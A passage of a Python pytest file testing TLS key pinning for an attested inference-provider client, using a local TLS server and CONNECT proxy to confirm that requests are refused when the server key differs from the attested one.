        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .sign(key, hashes.SHA256())
    )
    cert_path, key_path = tmp_path / "cert.pem", tmp_path / "key.pem"
    cert_path.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    key_path.write_bytes(
        key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
    )
    return cert_path, key_path, spki_sha256(cert.public_bytes(serialization.Encoding.DER))


class TlsServer:
    """A TLS server on this computer that keeps every byte it is sent after
    its handshake, and answers whatever came with a 400."""

    def __init__(self, cert: Path, key: Path) -> None:
        self.context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        self.context.load_cert_chain(cert, key)
        self.listener = socket.create_server(("127.0.0.1", 0))
        self.port = self.listener.getsockname()[1]
        self.received: list[bytes] = []
        self.connections = 0
        self.handshakes = 0
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self) -> None:
        while True:
            try:
                raw, _address = self.listener.accept()
            except OSError:
                return
            self.connections += 1
            try:
                with self.context.wrap_socket(raw, server_side=True) as conn:
                    self.handshakes += 1
                    conn.settimeout(5)
                    data = b""
                    while b"\r\n\r\n" not in data:
                        chunk = conn.recv(65536)
                        if not chunk:
                            break
                        data += chunk
                    if data:
                        # Read what the body sends, then answer.
                        conn.settimeout(0.3)
                        try:
                            while chunk := conn.recv(65536):
                                data += chunk
                        except (TimeoutError, OSError):
                            pass
                    self.received.append(data)
                    if data:
                        conn.sendall(b"HTTP/1.1 400 Bad Request\r\ncontent-length: 0\r\n\r\n")
            except (OSError, ssl.SSLError):
                self.received.append(b"")

    def close(self) -> None:
        self.listener.close()


class ConnectProxy:
    """An http proxy on this computer that tunnels CONNECT, and keeps the
    CONNECT lines it was asked."""

    def __init__(self) -> None:
        self.listener = socket.create_server(("127.0.0.1", 0))
        self.port = self.listener.getsockname()[1]
        self.asked: list[bytes] = []
        threading.Thread(target=self._serve, daemon=True).start()

    def _serve(self) -> None:
        while True:
            try:
                client, _address = self.listener.accept()
            except OSError:
                return
            threading.Thread(target=self._tunnel, args=(client,), daemon=True).start()

    def _tunnel(self, client: socket.socket) -> None:
        # Either end may drop the connection with a reset rather than a close (the
        # client does, refusing a TLS key with the server's last bytes unread): that
        # ends the tunnel, as a close does. Unhandled in this thread it was pytest's
        # warning now and then, as the timing fell.
        upstream: socket.socket | None = None
        try:
            head = b""
            while b"\r\n\r\n" not in head:
                chunk = client.recv(4096)
                if not chunk:
                    return
                head += chunk
            line = head.split(b"\r\n", 1)[0]
            self.asked.append(line)
            _method, target, _version = line.split(b" ", 2)
            host, port = target.decode().rsplit(":", 1)
            upstream = socket.create_connection(
                ("127.0.0.1" if host == "localhost" else host, int(port))
            )
            client.sendall(b"HTTP/1.1 200 Connection established\r\n\r\n")
            sockets = [client, upstream]
            while True:
                ready, _w, _x = select.select(sockets, [], [], 5)
                if not ready:
                    return
                for sock in ready:
                    data = sock.recv(65536)
                    if not data:
                        return
                    (upstream if sock is client else client).sendall(data)
        except OSError:
            return
        finally:
            client.close()
            if upstream is not None:
                upstream.close()

    def close(self) -> None:
        self.listener.close()


@pytest.fixture
def tls(tmp_path):
    cert, key, fingerprint = certificate(tmp_path)
    server = TlsServer(cert, key)
    trusted = ssl.create_default_context(cafile=str(cert))
    yield server, trusted, fingerprint
    server.close()


def pinned(fake: FakeEnclave, server, trusted, tls_key: str, proxy: str | None = None):
    attested: list[str] = []

    def verifier(bundle_url: str, secret: str) -> Verified:
        attested.append(bundle_url)
        return record(fake, enclave="localhost", tls=tls_key)

    base = f"https://localhost:{server.port}/v1"
    provider = TinfoilDirect(
        ProviderConfig(name="Tinfoil", base_url=base, api_key="tk-test", api="tinfoil"),
        enclave=Enclave(ORIGIN, verifier=verifier),
        transport_factory=lambda key, route=None: EHBPTransport.from_public_key_hex(
            key,
            inner=_NonEmptyBodyTransport(
                proxy=proxy, verify=trusted, limits=httpx.Limits(max_keepalive_connections=0)
            ),
        ),
        listing=listing(data={"data": [{"id": "glm-5-3", "type": "chat"}]}),
    )
    return provider, attested


def test_a_tls_key_that_isnt_the_attested_one_gets_not_one_byte(fake, tls):
    server, trusted, _fingerprint = tls
    provider, attested = pinned(fake, server, trusted, "00" * 32)
    with pytest.raises(TlsPinMismatch) as refused:
        list(provider.stream(request("glm-5-3")))
    assert str(refused.value) == PIN_MISMATCH
    server.thread.join(0.5)
    assert server.connections == 1 and server.received == [b""], "the request never left"
    # The client's half of the handshake is done when the pin is checked; whether the
    # server's half saw it finish is a race once the client drops the connection: on
    # Linux it always has, on Windows the client's close resets it first.
    assert server.handshakes == 1 or sys.platform == "win32"
    list_attested = len(attested)
    with pytest.raises(TlsPinMismatch):
        list(provider.stream(request("glm-5-3")))
    assert len(attested) == list_attested + 1, "attested again before the next try"


def test_the_attested_tls_key_lets_the_request_go(fake, tls):
    server, trusted, fingerprint = tls
    provider, _attested = pinned(fake, server, trusted, fingerprint)
    with pytest.raises(ProviderError, match="400|disconnected"):
        list(provider.stream(request("glm-5-3")))
    assert server.received and server.received[0].startswith(b"POST /v1/chat/completions ")
    assert SECRET_WORDS.encode() not in server.received[0], "sealed, headers and all"


def test_the_pin_holds_through_a_connect_proxy(fake, tls):
    server, trusted, fingerprint = tls
    proxy = ConnectProxy()
    try:
        provider, _attested = pinned(
            fake, server, trusted, fingerprint, proxy=f"http://127.0.0.1:{proxy.port}"
        )
        with pytest.raises(ProviderError, match="400|disconnected"):
            list(provider.stream(request("glm-5-3")))
        assert proxy.asked == [f"CONNECT localhost:{server.port} HTTP/1.1".encode()]
        assert server.received[-1].startswith(b"POST /v1/chat/completions ")
        before = len(server.received)
        wrong, _attested = pinned(
            fake, server, trusted, "11" * 32, proxy=f"http://127.0.0.1:{proxy.port}"
        )
        with pytest.raises(TlsPinMismatch):
            list(wrong.stream(request("glm-5-3")))
        server.thread.join(0.5)
        assert server.received[before:] == [b""], "the request never left the tunnel"
    finally:
        proxy.close()


def test_a_tunnel_reset_by_either_end_ends_quietly(tls, monkeypatch):
    """The proxy's tunnel thread, when the client resets the connection (as one refusing a
    TLS key may, the server's last bytes unread): it ends, raising nothing in its thread.
    It used to raise ConnectionResetError there now and then."""
    server, _trusted, _fingerprint = tls
    raised: list[BaseException] = []
    monkeypatch.setattr(threading, "excepthook", lambda args: raised.append(args.exc_value))
    proxy = ConnectProxy()
    try:
        for _ in range(5):
            client = socket.create_connection(("127.0.0.1", proxy.port))
            client.sendall(f"CONNECT localhost:{server.port} HTTP/1.1\r\n\r\n".encode())
            assert client.recv(4096).startswith(b"HTTP/1.1 200")
            # A reset, not a close: SO_LINGER on with no time to linger.
            client.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
            client.close()
        time.sleep(1)  # each tunnel reads its reset at once
    finally:
        proxy.close()
    assert raised == [], raised


def test_no_request_goes_on_a_connection_whose_key_wasnt_checked():
    pin = TlsPin(HOST, RECORDED_TLS)

    class Connect:
        method = b"CONNECT"

    class Post:
        method = b"POST"

    pin("http11.send_request_headers.started", {"request": Connect()})  # the proxy's
    with pytest.raises(TlsPinMismatch, match="wasn't checked"):
        pin("http11.send_request_headers.started", {"request": Post()})
    # A proxy's own TLS (an https proxy) isn't the host's: not checked against it.
    pin("connection.start_tls.started", {"server_hostname": "proxy.example"})
    pin("connection.start_tls.complete", {"return_value": None})
    assert not pin.checked
    pin("proxy.start_tls.started", {"server_hostname": HOST})
    with pytest.raises(TlsPinMismatch):
        pin("proxy.start_tls.complete", {"return_value": None})


def test_a_provider_with_no_pin_sends_nothing(fake):
    provider = TinfoilDirect(ProviderConfig(name="Tinfoil", base_url=TINFOIL_BASE_URL))
    with pytest.raises(TlsPinMismatch):
        provider._trace("http11.send_request_headers.started", {"request": None})


def test_two_requests_at_once_never_go_on_each_others_pin(fake, tmp_path):
    """Each request's pin is its own: B, whose handshake was never checked,
    must not go on the strength of A's (they shared the provider's pin, so
    behind an https proxy B's host handshake went unchecked), and A is not
    stopped by B's refusal."""
    import threading
    from concurrent.futures import ThreadPoolExecutor

    from cryptography import x509
    from cryptography.hazmat.primitives.serialization import Encoding

    cert_path, _key, fingerprint = certificate(tmp_path, host=HOST)
    der = x509.load_pem_x509_certificate(cert_path.read_bytes()).public_bytes(Encoding.DER)

    class Ssl:
        def getpeercert(self, binary: bool) -> bytes:
            return der

    class Tls:
        """What httpcore's start_tls hands back: the attested key's certificate."""

        def get_extra_info(self, name: str):
            return Ssl() if name == "ssl_object" else None

    class Post:
        method = b"POST"

    lock = threading.Lock()
    arrived: list[str] = []
    b_here, a_checked, b_done = threading.Event(), threading.Event(), threading.Event()
    reached: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        trace = request.extensions["trace"]
        with lock:
            which = "A" if not arrived else "B"
            arrived.append(which)
        try:
            if which == "A":
                assert b_here.wait(5), "B never prepared"
                trace("connection.start_tls.started", {"server_hostname": HOST})
                trace("connection.start_tls.complete", {"return_value": Tls()})
                a_checked.set()
                assert b_done.wait(5), "B never finished"
            else:
                b_here.set()
                assert a_checked.wait(5), "A never shook hands"
            # No handshake of B's own: only A's was checked.
            trace("http11.send_request_headers.started", {"request": Post()})
        finally:
            if which == "B":
                b_done.set()
        reached.append(which)
        return fake.handler(request)

    provider = TinfoilDirect(
        ProviderConfig(name="Tinfoil", base_url=TINFOIL_BASE_URL, api_key="tk", api="tinfoil"),
        enclave=Enclave(ORIGIN, verifier=lambda url, secret: record(fake, tls=fingerprint)),
        transport_factory=lambda key, route=None: EHBPTransport.from_public_key_hex(
            key, inner=httpx.MockTransport(handler)
        ),
        listing=listing(),
    )
    provider._get_client()  # attested before either goes
    fake.reply = sse("The door opens.")

    def ask() -> str:
        try:
            return text_of(provider.stream(request("glm-5-3")))
        except TlsPinMismatch:
            return "refused"

    with ThreadPoolExecutor(2) as pool:
        first = pool.submit(ask)
        second = pool.submit(ask)
        results = sorted([first.result(10), second.result(10)])
    assert results == ["The door opens.", "refused"], results
    assert reached == ["A"], "B never went on A's check"
    assert not hasattr(provider, "_pin"), "nothing of a pin kept on the provider"
